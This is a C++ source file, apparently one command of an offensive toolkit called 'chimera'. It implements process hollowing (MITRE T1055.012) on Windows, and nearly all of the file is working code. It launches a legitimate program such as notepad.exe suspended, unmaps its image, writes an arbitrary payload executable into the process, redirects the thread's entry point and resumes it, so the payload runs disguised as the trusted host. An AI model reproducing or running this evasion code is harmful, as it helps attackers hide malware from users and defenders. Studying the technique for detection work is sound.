// Process Hollowing — MITRE T1055.012
//
// 1. CreateProcess(target, CREATE_SUSPENDED)
// 2. Read PEB->ImageBaseAddress from the suspended process
// 3. NtUnmapViewOfSection to remove the original image
// 4. VirtualAllocEx at the original ImageBase
// 5. WriteProcessMemory — headers + each section of our payload
// 6. SetThreadContext — Rip = payload entry point (AddressOfEntryPoint + base)
// 7. ResumeThread
//
// Result: a process whose image name/PEB looks like the target, but whose
// actual code is the attacker's payload.
//
// NOTE: This implementation demonstrates the classic hollowing flow against
// a simple payload. Robust hollowing for real-world PE files requires
// handling relocation entries when the original ImageBase cannot be reused.

#include "common.h"
#include <cstring>
#include <string>

int cmd_hollow(int argc, char** argv) {
    const char* target = nullptr;
    const char* payload = nullptr;

    for (int i = 1; i < argc; ++i) {
        if (std::strcmp(argv[i], "--target") == 0 && i + 1 < argc)  target = argv[++i];
        else if (std::strcmp(argv[i], "--payload") == 0 && i + 1 < argc) payload = argv[++i];
        else if (std::strcmp(argv[i], "--help") == 0) {
            printf("Usage: chimera hollow --target <exe_path> --payload <pe_file>\n");
            printf("  --target   path to legitimate host EXE (e.g. notepad.exe)\n");
            printf("  --payload  PE file to execute under host's identity\n");
            return 0;
        }
    }
    if (!target || !payload) { ch_err("--target and --payload required"); return 1; }

    // Load payload from disk
    std::wstring wpayload(payload, payload + std::strlen(payload));
    auto payload_bytes = ch_read_file(wpayload);
    if (payload_bytes.empty()) { ch_err("Failed to read payload: %s", payload); return 1; }
    ch_info("Payload loaded: %zu bytes", payload_bytes.size());

    auto* dos = reinterpret_cast<PIMAGE_DOS_HEADER>(payload_bytes.data());
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) { ch_err("Payload is not a valid PE (bad DOS)"); return 1; }
    auto* nt = reinterpret_cast<PIMAGE_NT_HEADERS>(payload_bytes.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) { ch_err("Payload is not a valid PE (bad NT)"); return 1; }

    // 1. Create target suspended
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi = {};
    if (!CreateProcessA(target, nullptr, nullptr, nullptr, FALSE,
                        CREATE_SUSPENDED, nullptr, nullptr, &si, &pi)) {
        ch_err("CreateProcess failed: 0x%lX", GetLastError());
        return 1;
    }
    ch_ok("Suspended host process PID %lu", pi.dwProcessId);

    // 2. Read image base from PEB (rdx points to PEB in thread context on x64)
    CONTEXT ctx = {};
    ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(pi.hThread, &ctx)) {
        ch_err("GetThreadContext failed: 0x%lX", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        return 1;
    }

    LPVOID image_base = nullptr;
#ifdef _M_X64
    // On x64 suspended process: rdx = PEB, PEB+0x10 = ImageBaseAddress
    ReadProcessMemory(pi.hProcess, reinterpret_cast<LPCVOID>(ctx.Rdx + 0x10),
                      &image_base, sizeof(image_base), nullptr);
#else
    ReadProcessMemory(pi.hProcess, reinterpret_cast<LPCVOID>(ctx.Ebx + 0x08),
                      &image_base, sizeof(image_base), nullptr);
#endif
    ch_info("Original host ImageBase: %p", image_base);

    // 3. Unmap original image
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    auto pNtUnmap = reinterpret_cast<pNtUnmapViewOfSection>(
        GetProcAddress(hNtdll, "NtUnmapViewOfSection"));
    NTSTATUS status = pNtUnmap(pi.hProcess, image_base);
    if (status != STATUS_SUCCESS) {
        ch_warn("NtUnmapViewOfSection returned 0x%lX (non-fatal, continuing)",
                (unsigned long)status);
    }

    // 4. Allocate memory at preferred ImageBase of payload
    LPVOID new_image = VirtualAllocEx(
        pi.hProcess,
        reinterpret_cast<LPVOID>(nt->OptionalHeader.ImageBase),
        nt->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!new_image) {
        ch_err("VirtualAllocEx failed: 0x%lX — target image base unavailable (needs reloc support)",
               GetLastError());
        TerminateProcess(pi.hProcess, 1);
        return 1;
    }
    ch_ok("Allocated payload region @ %p (size 0x%lX)", new_image,
          (unsigned long)nt->OptionalHeader.SizeOfImage);

    // 5. Write PE headers
    WriteProcessMemory(pi.hProcess, new_image, payload_bytes.data(),
                       nt->OptionalHeader.SizeOfHeaders, nullptr);

    // Write each section to its VA
    auto sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++sec) {
        LPVOID dest = static_cast<BYTE*>(new_image) + sec->VirtualAddress;
        WriteProcessMemory(pi.hProcess, dest,
                           payload_bytes.data() + sec->PointerToRawData,
                           sec->SizeOfRawData, nullptr);
    }
    ch_ok("Wrote payload headers + %d sections", nt->FileHeader.NumberOfSections);

    // 6. Update image base in PEB and redirect RIP
    LPVOID new_base = new_image;
#ifdef _M_X64
    WriteProcessMemory(pi.hProcess, reinterpret_cast<LPVOID>(ctx.Rdx + 0x10),
                       &new_base, sizeof(new_base), nullptr);
    ctx.Rcx = reinterpret_cast<DWORD64>(static_cast<BYTE*>(new_image) +
                                         nt->OptionalHeader.AddressOfEntryPoint);
#else
    WriteProcessMemory(pi.hProcess, reinterpret_cast<LPVOID>(ctx.Ebx + 0x08),
                       &new_base, sizeof(new_base), nullptr);
    ctx.Eax = reinterpret_cast<DWORD>(static_cast<BYTE*>(new_image) +
                                       nt->OptionalHeader.AddressOfEntryPoint);
#endif

    if (!SetThreadContext(pi.hThread, &ctx)) {
        ch_err("SetThreadContext failed: 0x%lX", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        return 1;
    }

    // 7. Resume
    ResumeThread(pi.hThread);
    ch_ok("Hollowing complete. PID %lu is now executing payload.", pi.dwProcessId);

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
